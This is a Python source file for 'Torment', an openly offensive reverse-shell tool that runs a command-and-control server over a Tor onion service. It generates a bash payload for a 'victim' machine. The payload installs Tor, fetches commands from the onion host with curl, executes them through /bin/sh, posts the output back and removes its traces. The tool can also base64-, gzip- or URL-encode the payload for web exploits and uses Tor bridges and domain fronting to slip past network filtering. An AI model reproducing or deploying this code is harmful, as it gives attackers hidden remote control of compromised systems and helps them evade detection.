#Made By Knollbyte

from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import urllib.parse
import threading
import sys
import re
import os
import shlex
import socket
import argparse
import base64
import gzip
import time
import tarfile
import shutil
import urllib.request
import subprocess
import signal
import atexit
import json
from pathlib import Path

print("Welcoime to Torment - A Tor Reverse Shell")
TOR_PROCESS = None
TOR_LOG = None
TOR_HOST = "127.0.0.1"
TOR_PORT = 9050
FILE = b""
lock = threading.Lock()

clients = 0
clients_lock = threading.Lock()

def progress_bar(label, current, total, status=""):
    width = 30
    percent = min(100, int(current * 100 / total)) if total else 0
    filled = int(width * percent / 100)
    bar = "#" * filled + "-" * (width - filled)

    print(
        f"\r{label} [{bar}] {percent:3d}% {status}",
        end="",
        flush=True
    )

    if percent >= 100:
        print()


def download_tor(url, destination):
    print("[*] Downloading Tor Expert Bundle...")

    with urllib.request.urlopen(url, timeout=30) as response:
        total = int(response.headers.get("Content-Length", 0))
        downloaded = 0

        with open(destination, "wb") as file:
            while True:
                chunk = response.read(1024 * 1024)

                if not chunk:
                    break

                file.write(chunk)
                downloaded += len(chunk)

                if total:
                    progress_bar(
                        "[DOWNLOAD]",
                        downloaded,
                        total,
                        f"{downloaded // 1048576} MB"
                    )
                else:
                    print(
                        f"\r[DOWNLOAD] {downloaded // 1048576} MB",
                        end="",
                        flush=True
                    )

    if total and downloaded != total:
        raise RuntimeError("Incomplete Tor bundle download.")

    if not total:
        print(f"\r[DOWNLOAD] Complete: {downloaded // 1048576} MB")
    elif downloaded == total:
        print()


def extract_tor(archive, directory):
    print("[*] Extracting Tor Expert Bundle...")

    with tarfile.open(archive, "r:gz") as tar:
        members = tar.getmembers()
        total = len(members)

        for index, member in enumerate(members, 1):
            tar.extract(member, path=directory, filter="data")

            progress_bar(
                "[EXTRACT]",
                index,
                total,
                f"{index}/{total} files"
            )




def wait_for_tor(timeout=60, retries=1):
    global TOR_PROCESS

    log_path = Path.cwd() / ".tor" / "tor.log"

    fallbacks = [
        "Initial Tor connection",
        "Trying Snowflake bridges"
    ]

    for attempt in range(retries + 1):
        percent = 0
        last_status = "Waiting for Tor..."
        start = time.monotonic()

        print(f"\n[*] {fallbacks[min(attempt, len(fallbacks) - 1)]}")

        with open(log_path, "r") as log:
            while time.monotonic() - start < timeout:

                if TOR_PROCESS is None or TOR_PROCESS.poll() is not None:
                    raise RuntimeError(
                        "Tor exited unexpectedly. Check .tor/tor.log"
                    )

                line = log.readline()

                if not line:
                    time.sleep(0.25)
                    continue

                match = re.search(r"Bootstrapped\s+(\d+)%", line)

                if not match:
                    continue

                percent = int(match.group(1))

                status_match = re.search(
                    r"Bootstrapped\s+\d+%\s*(?:\([^)]+\))?:?\s*(.*)",
                    line
                )

                if status_match:
                    last_status = status_match.group(1).strip()

                progress_bar(
                    "[TOR]",
                    percent,
                    100,
                    last_status[:55]
                )

                if percent >= 100:
                    print("\n[+] Tor successfully bootstrapped.")
                    return True

        print(f"\n[!] Bootstrap timed out at {percent}%.")

        if attempt >= retries:
            print("[!] All Tor attempts exhausted.")
            return False

        print("[*] Preparing fallback configuration...")

        # Stop Tor without deleting its installation
        stop_tor()

        torrc = Path.cwd() / ".tor" / "torrc"

        # Read existing torrc configuration
        torrc_lines = torrc.read_text().splitlines()

        # Enable bridges
        if any(line.strip().startswith("UseBridges") for line in torrc_lines):
            torrc_lines = [
                "UseBridges 1"
                if line.strip().startswith("UseBridges")
                else line
                for line in torrc_lines
            ]
        else:
            torrc_lines.append("UseBridges 1")

        # Load pluggable transport configuration
        pt_config = (
            Path.cwd() / ".tor" / "tor" /
            "pluggable_transports" / "pt_config.json"
        )

        try:
            with open(pt_config, "r", encoding="utf-8") as f:
                pt_data = json.load(f)

            bridges = [
                f"Bridge {bridge}"
                for bridge in pt_data.get("bridges", {}).get("snowflake", [])
            ]

            if not bridges:
                raise ValueError("No Snowflake bridges found.")

        except (OSError, json.JSONDecodeError, ValueError) as e:
            print(f"[!] Failed to load Snowflake bridges: {e}")
            return False

        # Remove existing Bridge lines to avoid duplicates
        torrc_lines = [
            line for line in torrc_lines
            if not line.strip().startswith("Bridge ")
        ]

        # Add Snowflake bridges
        torrc_lines.extend(bridges)

        # Save updated configuration
        torrc.write_text("\n".join(torrc_lines) + "\n")

        print(f"[+] Added {len(bridges)} Snowflake bridges.")
        print("[*] Restarting Tor with Snowflake configuration...")

        # Restart Tor
        if not restart_tor():
            print("[!] Snowflake bootstrap failed.")
            return False

        print("[+] Tor successfully connected using Snowflake bridges.")
        return True

    return False




def install_tor(host="127.0.0.1", port=9050, hidden_service_port=8080):
    global TOR_PROCESS, TOR_LOG

    directory = Path.cwd() / ".tor"
    archive = directory / "tor-expert-bundle.tar.gz"

    arch = os.uname().machine

    if arch not in ("x86_64", "aarch64"):
        raise RuntimeError(f"Unsupported architecture: {arch}")

    if not 1 <= port <= 65535:
        raise ValueError("Invalid SOCKS port.")

    if TOR_PROCESS and TOR_PROCESS.poll() is None:
        raise RuntimeError("Tor is already running.")

    # Prepare directory
    directory.mkdir(exist_ok=True)

    url = (
        "https://archive.torproject.org/tor-package-archive/"
        f"torbrowser/16.0.4/tor-expert-bundle-linux-{arch}-16.0.4.tar.gz"
    )

    # Download
    download_tor(url, archive)

    # Extract
    extract_tor(archive, directory)

    # Locate files
    tor_binary = directory / "tor" / "tor"
    tor_data = directory / "tor" / "tor-data"
    hidden_service = directory / "hidden_service"
    torrc = directory / "torrc"

    if not tor_binary.is_file():
        raise FileNotFoundError("Tor executable not found.")

    if not os.access(tor_binary, os.X_OK):
        raise PermissionError("Tor binary is not executable.")

    # Create directories
    tor_data.mkdir(parents=True, exist_ok=True)
    hidden_service.mkdir(parents=True, exist_ok=True)

    os.chmod(tor_data, 0o700)
    os.chmod(hidden_service, 0o700)

    # Generate torrc
    torrc.write_text(f"""\
SocksPort {host}:{port}
DataDirectory {tor_data.resolve()}

Log notice stdout

UseBridges 0

AvoidDiskWrites 1
CookieAuthentication 1
DormantCanceledByStartup 1

ClientTransportPlugin meek_lite,obfs2,obfs3,obfs4,scramblesuit,webtunnel,snowflake exec .tor/tor/pluggable_transports/lyrebird
ClientTransportPlugin conjure exec .tor/tor/pluggable_transports/conjure-client -registerURL https://registration.refraction.network/api

HiddenServiceDir {hidden_service.resolve()}
HiddenServiceVersion 3
HiddenServicePort {hidden_service_port} {host}:{hidden_service_port}
""")

    print("[+] Tor configuration created.")

    # Start Tor
    TOR_LOG = open(directory / "tor.log", "w", buffering=1)

    TOR_PROCESS = subprocess.Popen(
        [str(tor_binary.resolve()), "-f", str(torrc.resolve())],
        cwd=Path.cwd(),
        stdout=TOR_LOG,
        stderr=subprocess.STDOUT,
        start_new_session=True
    )

    print(f"[+] Tor PID: {TOR_PROCESS.pid}")
    print(f"[+] SOCKS proxy: {host}:{port}")

    # Wait for bootstrap
    wait_for_tor()

    print("[+] Tor successfully connected.")

    return str(torrc)


def restart_tor():
    global TOR_PROCESS, TOR_LOG

    directory = Path.cwd() / ".tor"

    tor_binary = directory / "tor" / "tor"
    torrc = directory / "torrc"

    if not tor_binary.is_file():
        raise FileNotFoundError("Tor executable not found.")

    if not torrc.is_file():
        raise FileNotFoundError("torrc configuration not found.")

    # Stop existing process without deleting installation
    stop_tor()

    # Reopen log
    TOR_LOG = open(directory / "tor.log", "w", buffering=1)

    # Start Tor with updated configuration
    TOR_PROCESS = subprocess.Popen(
        [str(tor_binary.resolve()), "-f", str(torrc.resolve())],
        cwd=Path.cwd(),
        stdout=TOR_LOG,
        stderr=subprocess.STDOUT,
        start_new_session=True
    )

    print(f"[+] Tor restarted. PID: {TOR_PROCESS.pid}")

    return wait_for_tor()



def stop_tor(*_, cleanup=False):
    global TOR_PROCESS, TOR_LOG

    if TOR_PROCESS and TOR_PROCESS.poll() is None:
        print("\n[*] Stopping Tor...")

        TOR_PROCESS.terminate()

        try:
            TOR_PROCESS.wait(timeout=5)
        except subprocess.TimeoutExpired:
            TOR_PROCESS.kill()
            TOR_PROCESS.wait()

    TOR_PROCESS = None

    if TOR_LOG and not TOR_LOG.closed:
        TOR_LOG.close()

    TOR_LOG = None

    if cleanup:
        shutil.rmtree(Path.cwd() / ".tor", ignore_errors=True)
        print("[+] Tor stopped and .tor directory removed.")
    else:
        print("[+] Tor stopped.")



def handle_signal(signum, frame):
    stop_tor(cleanup=True)
    raise SystemExit(128 + signum)


def check_tor():
    try:
        with socket.create_connection((TOR_HOST, TOR_PORT), timeout=3):
            print("[+] Tor is running", flush=True)
            return True
    except OSError:
        print("[-] Tor is not running (SOCKS proxy unavailable)", flush=True)
        print(f"    Expected: {TOR_HOST}:{TOR_PORT}", flush=True)
        return False

def load_torrc(path):
    path = os.path.abspath(path)
    base = os.path.dirname(path)

    hidden_dir = None
    hidden_port = None

    with open(path, "r") as f:
        for raw in f:
            line = raw.strip()

            if not line or line.startswith("#"):
                continue

            parts = shlex.split(line)

            if not parts:
                continue

            if parts[0] == "HiddenServiceDir" and len(parts) >= 2:
                hidden_dir = parts[1]

            elif parts[0] == "HiddenServicePort" and len(parts) >= 3:
                hidden_port = parts[1:]

    if not hidden_dir:
        raise ValueError("HiddenServiceDir not found in torrc")

    if not hidden_port:
        raise ValueError("HiddenServicePort not found in torrc")

    if hidden_dir.startswith("./"):
        hidden_dir = os.path.join(base, hidden_dir)

    hidden_dir = os.path.abspath(hidden_dir)

    onion_port = int(hidden_port[0])

    target = hidden_port[1]

    if ":" not in target:
        raise ValueError("Invalid HiddenServicePort target")

    bind_host, bind_port = target.rsplit(":", 1)
    bind_port = int(bind_port)

    hostname_path = os.path.join(hidden_dir, "hostname")

    with open(hostname_path, "r") as f:
        hostname = f.read().strip()
    print(f"Hidden Service: {hostname}", flush=True)
    print(f"Tor Port:      {onion_port}", flush=True)
    print(f"Local Target:  {bind_host}:{bind_port}", flush=True)
    print(f"Victim Timeout Time: {TIMEOUT}", flush=True)

    command = ""

    if not args.no_install_command:
        bash_config = (
            f"USE_BRIDGES={USE_BRIDGES}; "
            f"BRIDGES=({ ' '.join(shlex.quote(b) for b in TOR_BRIDGES) }); "
            f"TIMEOUT={TIMEOUT}; "
            """ARCH="$(uname -m)";PORT="";TOR_DIRECTORY=".tor"; if [[ -d "$TOR_DIRECTORY" ]]; then rm -rf "$TOR_DIRECTORY"; fi; for ((p=9050; p<=9150; p++)); do if ! (echo > /dev/tcp/127.0.0.1/$p) 2>/dev/null; then PORT=$p; echo "Found port: $PORT"; break; fi; done; if [[ -z "$PORT" ]]; then echo "No available ports found"; exit 1; fi; if [ "$ARCH" = "aarch64" ] || [ "$ARCH" = "x86_64" ]; then curl -fL "https://archive.torproject.org/tor-package-archive/torbrowser/16.0.4/tor-expert-bundle-linux-${ARCH}-16.0.4.tar.gz" -o tor-expert-bundle.tar.gz; else exit 1; fi; mkdir -p "${TOR_DIRECTORY}" && tar -xzf tor-expert-bundle.tar.gz -C "${TOR_DIRECTORY}/" && mkdir "${TOR_DIRECTORY}/tor/tor-data"; echo "U29ja3NQb3J0IDEyNy4wLjAuMToKRGF0YURpcmVjdG9yeSAudG9yL3Rvci90b3ItZGF0YQoKVXNlQnJpZGdlcyAwCgpBdm9pZERpc2tXcml0ZXMgMQpDb29raWVBdXRoZW50aWNhdGlvbiAxCkRvcm1hbnRDYW5jZWxlZEJ5U3RhcnR1cCAxCkNsaWVudFRyYW5zcG9ydFBsdWdpbiBtZWVrX2xpdGUsb2JmczIsb2JmczMsb2JmczQsc2NyYW1ibGVzdWl0LHdlYnR1bm5lbCxzbm93Zmxha2UgZXhlYyAudG9yL3Rvci9wbHVnZ2FibGVfdHJhbnNwb3J0cy9seXJlYmlyZApDbGllbnRUcmFuc3BvcnRQbHVnaW4gY29uanVyZSBleGVjIC50b3IvdG9yL3BsdWdnYWJsZV90cmFuc3BvcnRzL2Nvbmp1cmUtY2xpZW50IC1yZWdpc3RlclVSTCBodHRwczovL3JlZ2lzdHJhdGlvbi5yZWZyYWN0aW9uLm5ldHdvcmsvYXBpCgo=" | base64 -d > "${TOR_DIRECTORY}/tor/torrc"; sed -i "s/^SocksPort 127.0.0.1:.*/SocksPort 127.0.0.1:$PORT/" "${TOR_DIRECTORY}/tor/torrc";if ((USE_BRIDGES >= 2 && USE_BRIDGES <= 4)); then echo "H4sICHUgG2sCA2pzb24uc2gArVjrU6NIEP+ev6IlrAQNmlj3ZWOxXlbxcecmVtS62yPRmsBEWBE4hhgfyf9+PTNAQqJ7Wi5VEubR7193z1hd2x764TbzKpXUS6JJTYfnCgB1vAgUdUOBL+s7fPzgp9CszCqVr70T69BsVE6t9mG3c/odP896lx0Lfzvd62OrfSC+et/apyf/WNfn3dOTg8tznKuMGbmhC/wLMZd8oQV/nHc7W8wD2xgO8BXwV8xfjL+8gbJMZ8RgwFkyDinQuzh93ALrwQnGLoWRTwOXwcRPPbkE9yQYU7alzIkDJD6lZARRGCBpF9/AvGgCAZ8MI5eyOkw83/GApVHMwCUpAXccB75DUj8KF5kNkdnXxKejLdiP7tCjlIFWcNeAhC5oC6pqEMWcR0mjEJl0IsOjxN2Cgwh1SKVGQhlIPZKCR+4pjiEmaFotEILEAktJkkqL7YG+yJYh2x69i5CQMofEfngD0QipKLAo8N0xA/Z4N4wCqLE0If6Nh9wCwrwSFw+5XHg+A48GMaT0IS1WOSxikjB6nRmVBZnRFAwDYfQ73xlEDgmg3TvqmGoVx+jagIKNy3xOAQN904ABrrg8xAAOYRTUJvihGAIYng4CRNmYPwKYjWxidzffOdRBArW5sLeA7OKkBG9zhUOgr+6fr8b6q4ShDnkirC4yvricGyvb9jb0zO1Wr9ftteAyvA2jSZiBRjg+f97iEMqIIz6Y5494HvNvGYlajf8aTV0Xjg8pDyaZ3F7Tm4TGkEVSxg4xl9IkvEaUIIZMtVnBpRvcDNqzYClDWlMbkkpI5LA070jqeDhfz3noualpdEtDk42HyFRsEAR16J1anaOL42JfjCJTuTufUhsrdJtlshm+Z1ou01TUsgUKt1Ww9J9o2dSjnnVWDKzz/faZVQz3j9s9brk/yoKUUsbzT7CEKUjPGSRC8DtRECVmSO9pIvdhQd126f12OA4C2PmyzmOBmSghzqWa2iv0Gs+2gNGXdvK1kf8GpaI3aCHNNbVav29fje2WE6ZJ0BoMpv3+2G4Yn4kxahuHg+ffZromCLhDTM2+KrYq/f5gVd0CVctSPiInkySNl/E5v+iddI5Mpa+onGKjpkpZcqRv9JV5OepcfvtqIVNjr9aY2k3j84BLHmzoNXsr/9yr2dQa2JvGYC+f0QoGf1rf/+r2DkyNu3I6ImjxNE3GdL7j/Ky9j3badovFxKFo4KbGla3CYZQ4FJ6w5aUR5m3Mm4TaxnqHw7txkPoxZtMkSlxWMPPZtZjAJpReuz4jw4C6mMXjEIstVgcM5jywU5BBd0C7Yl5Bp2q6BIoN6ov8YM3klXhXQAIyxgsMdrm7Mf94VLF8S39PVenLqZq5ZKoKy6dbC/C7B+VKTqvKe3QozFvWoug8JEnIYzmH/dClD2ajGJPk0dR4XBJssGAksppUskajqGKo5O1GG2h6Xj839KzkyALXykZZnxLlSSghDhnIqangS4ifV2qpDdZb8bEpC658uGKKim9FUQULBYq1ZV3l86LG8hF6D5Hsdt5PxHwd5wtJdaW8ig1HHP+w4/x9Zu1fWAdQhyiBARx1L0B9FpJahtU9nJUoi87ymq6ipSw0o4yAt33RoLHv0395pGF9XR7S0Eei2I9Asz+xgQbSNTpMp9kGpG8tnDmGP6iTlkN/Sx+Lb1x/T9hn7wn7z+KgaBv4p3NdTLnjf10uy/VHXf5ztVpz+17Vo/VxFV5ICHTEPB14VBQV33y6lcM+ez5g3uwn6C9kvhX9s1+G/vdj//kTm3Hso7qvY1/6twT9H/xmgGY+N1ubarM+U3fQRYzfacwGfojbB34JMaI4vpwGz+ivUn4pquBc2K/ZxQ5Ze1d2VKGNJzZ+ZYgjFFYXNw5+HeKm+C4wxHpADccjCXHwWCY9x7BIUXD9Gz9lW1KSNrXXeONdjZK0//UgYWAzv5YQVOWdh7Bb6tYxbHGAbbm4CtWU/jY63A/hB4vCLCWzq2QYJXeo+hO2J8G2Bcp2AWke1pWzvQxxsxzi7HKdYX6KHRYvh6za729Xt6s3WtEYsrA1FyVkRCbWF0WTbPOgFvuWwTanySgSmo6TsJLrLC4rJU1tMJ7m8VykyYjyq1EJwnxB3IpKsxJpzRcJm3NCaezStGT3Vm4vq1GSITz1i9TrV2RQFpScK56Jel2SGJX4ZZmv8K7XTz+xfqjMY5BHsZT/eeYvl56F4vDmvrfY9lbyDJNKZllGNEcYqoK5VOMWNTjEsLS1z48R/pe9fYtDByvXGsdTuLKEl7TszlH650H+/4LiYjaV6xV+xq/Cvd/KzsopGQKbmDuQMnPnP7myXAzIEgAA" | base64 -d | gzip -d > ${TOR_DIRECTORY}/json.sh; case "$USE_BRIDGES" in 2) BRIDGE_TYPE="obfs4" ;; 3) BRIDGE_TYPE="snowflake" ;; 4) BRIDGE_TYPE="meek" ;; esac; mapfile -t BRIDGES < <(cat "${TOR_DIRECTORY}/tor/pluggable_transports/pt_config.json" | bash "${TOR_DIRECTORY}/json.sh" -l | grep -F "\\\"bridges\\\",\\\"${BRIDGE_TYPE}\\\"" | cut -f2 | tr -d '"'); rm -rf "${TOR_DIRECTORY}/json.sh"; fi; if ((USE_BRIDGES >= 1 && USE_BRIDGES <= 4)); then sed -i 's/^UseBridges 0$/UseBridges 1/' "${TOR_DIRECTORY}/tor/torrc"; if ((${#BRIDGES[@]} > 0)); then for bridge in "${BRIDGES[@]}"; do echo "Bridge $bridge" >> "${TOR_DIRECTORY}/tor/torrc"; done; else echo "No bridges provided."; fi; fi; """
        )

        encoded = base64.b64encode(
            bash_config.encode()
        ).decode()

        command += f'eval "$(echo "{encoded}" | base64 -d)"; '
        command += """LD_LIBRARY_PATH="${TOR_DIRECTORY}/tor${LD_LIBRARY_PATH:+:$LD_LIBRARY_PATH}" nohup "${TOR_DIRECTORY}/tor/tor" -f "${TOR_DIRECTORY}/tor/torrc" > "${TOR_DIRECTORY}/tor/tor.log" 2>&1 & TOR_PID=$!; trap \'kill "$TOR_PID" 2>/dev/null; wait "$TOR_PID" 2>/dev/null; rm -rf -- "${TOR_DIRECTORY}"\' EXIT; START=$SECONDS; until grep -q "Bootstrapped 100%" "${TOR_DIRECTORY}/tor/tor.log"; do kill -0 "$TOR_PID" 2>/dev/null || { echo "Tor exited unexpectedly"; exit 1; }; (( SECONDS - START >= TIMEOUT )) && { echo "Tor bootstrap timed out"; exit 1; }; sleep 1; done; if kill -0 "$TOR_PID" 2>/dev/null && grep -q "Bootstrapped 100%" "${TOR_DIRECTORY}/tor/tor.log"; then echo "Tor ready";"""

    command += (
        f'onion_port="{onion_port}"; '
        f'onion="{hostname}"; '
        f'C="--connect-timeout 20 --proxy socks5h://127.0.0.1:9050 http://${{onion}}:${{onion_port}}"; '
        'while true; do '
        'curl -Ns $C | while IFS= read -r line; do '
        '[ "$line" = "exit" ] && exit 42; '
        'output=$(/bin/sh -c "$line" 2>&1); '
        'curl -s -X POST --data-binary "$output" $C >/dev/null; '
        'done; '
        'status=${PIPESTATUS[1]}; '
        '[ "$status" = 42 ] && break; '
        'sleep 2; '
        'done; '
        'kill "$TOR_PID" 2>/dev/null; '
        'wait "$TOR_PID" 2>/dev/null; '
        'rm -rf -- "${TOR_DIRECTORY}"; '
        'rm -rf -- "tor-expert-bundle.tar.gz"; '
    )

    if not args.no_install_command:
        command += " fi;"

    if args.encoding == "base64":
        encoded = base64.b64encode(command.encode()).decode()
        command = f'echo "{encoded}" | base64 -d | bash'

    elif args.encoding == "gzip":
        compressed = gzip.compress(command.encode())
        encoded = base64.b64encode(compressed).decode()
        command = f'echo "{encoded}" | base64 -d | gzip -d | bash'

    elif args.encoding == "url":
        command = urllib.parse.quote(command, safe="")

    if args.output:
        output = args.output if args.output.endswith(".sh") else args.output + ".sh"

        with open(output, "w") as f:
            f.write(command + "\n")

        print(f"Command saved to: {output}", flush=True)
    else:
        print("\nReverse Shell Command [BASH]:\n", flush=True)
        print(f"{command}\n\n", flush=True)

    return bind_host, bind_port


class Handler(BaseHTTPRequestHandler):

    def do_GET(self):
        global clients

        if self.path != "/":
            self.send_error(404)
            return

        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Cache-Control", "no-cache")
        self.send_header("Connection", "keep-alive")
        self.end_headers()

        with clients_lock:
            clients += 1
            print("[+] Connection Received", flush=True)

        last = None

        try:
            while True:
                with lock:
                    current = FILE

                if current != last:
                    self.wfile.write(current + b"\n")
                    self.wfile.flush()
                    last = current

                threading.Event().wait(0.2)

        except (BrokenPipeError, ConnectionResetError):
            pass

        finally:
            with clients_lock:
                clients -= 1
                print("[-] Connection Terminated", flush=True)

    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0))
        data = self.rfile.read(length)

        print(data.decode(errors="replace"), flush=True)

        self.send_response(200)
        self.send_header("Content-Length", "3")
        self.end_headers()
        self.wfile.write(b"OK\n")

    def log_message(self, *args):
        pass


def terminal_input():
    global FILE

    while True:
        try:
            line = input()
            with lock:
                FILE = line.encode()
        except EOFError:
            break


parser = argparse.ArgumentParser(add_help=False)
parser.add_argument("torrc", nargs="?", help="Path to torrc file")
parser.add_argument("-h", "--host", dest="host", default="127.0.0.1", help="Tor SOCKS host")
parser.add_argument("-p", "--port", dest="port", type=int, default=9050, help="Tor SOCKS port")
parser.add_argument("-b", "--bridges", action="append", metavar="BRIDGE", help="Client Tor bridges (repeatable). Use if the network blocks Tor connections")
parser.add_argument("-ir", "--use-internal-routing", choices=("obfs4", "snowflake", "meek"), help="Use internal routing that comes with the tor binary with the specified bridge type.")
parser.add_argument("-o", "--output",metavar="FILE", help="Write generated command to a .sh file")
parser.add_argument("--no-install-command", action="store_true", help="Skip automatic installation of the Tor client.")
parser.add_argument("-t","--timeout", type=int, default=120,help="Tor timeout for victim in seconds (default 120 [2 minutes])")
parser.add_argument("-e","--encoding",choices=["url", "base64", "gzip"],default=None,help="Command encoding (url or base64)")
parser.add_argument("--help", action="store_true")

args = parser.parse_args()

TOR_HOST = args.host
TOR_PORT = args.port
TIMEOUT = args.timeout
TOR_BRIDGES = args.bridges or []
if args.use_internal_routing:
    TOR_BRIDGES.clear()

bridge_types = set()

for bridge in TOR_BRIDGES:
    parts = bridge.split()

    if not parts:
        parser.error("Empty bridge specified.")

    bridge_type = parts[0].lower()

    if bridge_type not in ("meek_lite", "obfs2", "obfs3", "obfs4", "scramblesuit", "webtunnel", "snowflake"):
        parser.error(f"Unsupported bridge type: {bridge_type}")

    bridge_types.add(bridge_type)

if len(bridge_types) > 1:
    parser.error("Mixed bridge types detected.")

TOR_BRIDGE_TYPE = next(iter(bridge_types), None)

# Determine bridge mode
if args.use_internal_routing == "obfs4":
    USE_BRIDGES = 2

elif args.use_internal_routing == "snowflake":
    USE_BRIDGES = 3

elif args.use_internal_routing == "meek":
    USE_BRIDGES = 4

elif TOR_BRIDGE_TYPE:
    USE_BRIDGES = 1

else:
    USE_BRIDGES = 0

# Prevent conflicting configurations
if args.use_internal_routing and TOR_BRIDGES:
    parser.error("--use-internal-routing cannot be combined with -b/--bridges.")


if TOR_BRIDGE_TYPE:
    print(f"Bridge type: {TOR_BRIDGE_TYPE}")
    print(f"Bridge values: {TOR_BRIDGES}")

if args.use_internal_routing:
    print(f"Internal routing: {args.use_internal_routing}")



if args.help:
    print(f"""

USAGE:
    python3 {os.path.basename(sys.argv[0])} /path/to/torrc  [-h HOST] [-p PORT] [-b BRIDGE] [-ir TYPE] [-o FILE] [--no-install-command] [-t TIMEOUT] [-e ENCODING]

DESCRIPTION:
    Torment uses a Tor Onion Service to establish an HTTP-based
    reverse shell communication channel over the Tor network purely in bash.

TOR CONFIGURATION:
    Add these lines to your torrc file:
        HiddenServiceDir ./hidden_service
        HiddenServicePort 8080 127.0.0.1:8080

EXAMPLES:
    python3 {os.path.basename(sys.argv[0])} /etc/tor/torrc
    python3 {os.path.basename(sys.argv[0])} /etc/tor/torrc -h 127.0.0.1 -p 9051
    python3 {os.path.basename(sys.argv[0])} /etc/tor/torrc -b 'Bridge webtunnel 192.0.2.1:443 AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA url=https://bridge1.example/path ver=0.0.1' -b 'Bridge webtunnel 198.51.100.2:443 BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB url=https://bridge2.example/path ver=0.0.1'
    python3 {os.path.basename(sys.argv[0])} /etc/tor/torrc -ir snowflake -e gzip -t 60 -o torment.sh



ARGUMENTS:
    torrc              Path to your Tor configuration file.

OPTIONS:
    -h, --host HOST            Local Tor SOCKS proxy address.
                               Default: 127.0.0.1

    -p, --port PORT            Local Tor SOCKS proxy port.
                               Default: 9050

    -e --encoding TYPE        Encode the generated client command.
                              Available types:
                                url       URL encode the command (useful for web exploits)
                                base64    Base64 encode the command.
                                gzip      Gzip compress, then Base64 encode.
                              Default: Essential/No encoding.

    -o, --output FILE         Write the generated client command to a .sh file
                              Useful for hosting the client as a file and
                              retrieving it with a curl command, especially
                              in environments with text-size limits.

                              Automatically appends .sh if not provided.
    
    -b --bridges              Specify Tor bridges for the client.
                              Some networks restrict or block Tor traffic.
                              Bridges can help bypass these restrictions.

                              Get bridges from:
                              https://bridges.torproject.org/

                              Copy each bridge line and paste it inside
                              double quotes. Repeat -b for each bridge.

    -ir --use-internal-routing TYPE
                              Use Tor's built-in pluggable transports to
                              help bypass firewalls and network restrictions.

                              Tor includes transport configurations in:
                              /tor/pluggable_transports/pt_config.json

                              Supported types:
                                obfs4
                                  Obfuscates Tor traffic to make it harder
                                  to identify through protocol fingerprinting.
                                  Useful on networks that detect and block
                                  standard Tor connections. 

                                snowflake
                                  Routes connections through temporary,
                                  volunteer-operated proxies using WebRTC.
                                  Useful where direct Tor connections are
                                  blocked.

                                meek
                                  Uses domain fronting techniques to make
                                  Tor traffic appear associated with a
                                  permitted web service. Useful on networks
                                  that block Tor but allow selected web
                                  services.

                              Note: Effectiveness depends on network filtering
                              policies and the availability of supporting
                              infrastructure. No transport guarantees access.

                            (Automatically clears manually supplied bridges)
    
    [NOTE ABOUT BRIDGES: Manually supplied bridges (-b) cannot be combined
    with Tor's built-in pluggable transports (--use-internal-routing).
    Choose one method of routing at a time.]

    -t --timeout SECONDS
                              Set the maximum amount of time (in seconds)
                              the Tor client is allowed to run on the victim before
                              automatically shutting down and deleating itself due to a bad route.

                              Default: 120 seconds [2 minutes].

    --no-install-command
                              Skips the automatic Tor installation command.
                              Useful for debugging, testing, or manually
                              managing an existing Tor installation.

    --help                    Show this help message.
""")
    sys.exit(0)

if not args.torrc:
    print("[!] No torrc file provided.")
    install = input("[?] Install Tor temporarily? [y/N]: ").strip().lower()

    if install not in ("y", "yes"):
        sys.exit(0)

    try:
        args.torrc = install_tor(
            host=TOR_HOST,
            port=TOR_PORT,
            hidden_service_port=9999
        )

        atexit.register(lambda: stop_tor(cleanup=True))
        signal.signal(signal.SIGTERM, handle_signal)
        signal.signal(signal.SIGINT, handle_signal)

    except Exception as e:
        stop_tor(cleanup=True)
        print(f"[!] Tor installation failed: {e}")
        print("[!] The Issue Could be a running tor process on that port is causing issues try -p to change the port")

        sys.exit(1)

if not 1 <= TOR_PORT <= 65535:
    parser.error("Invalid SOCKS port.")

if not check_tor():
    sys.exit(1)

try:
    bind_host, bind_port = load_torrc(args.torrc)
except Exception as e:
    print(f"Tor configuration error: {e}", flush=True)
    sys.exit(1)

threading.Thread(target=terminal_input, daemon=True).start()

server = ThreadingHTTPServer((bind_host, bind_port), Handler)

print(f"Listening on http://{bind_host}:{bind_port}", flush=True)
print("Reverse Shell is Live [over HTTP]", flush=True)
print("[!]: Please Allow upto 5 minutes for clients to connect, as the tor network is a bit slow")


server.serve_forever()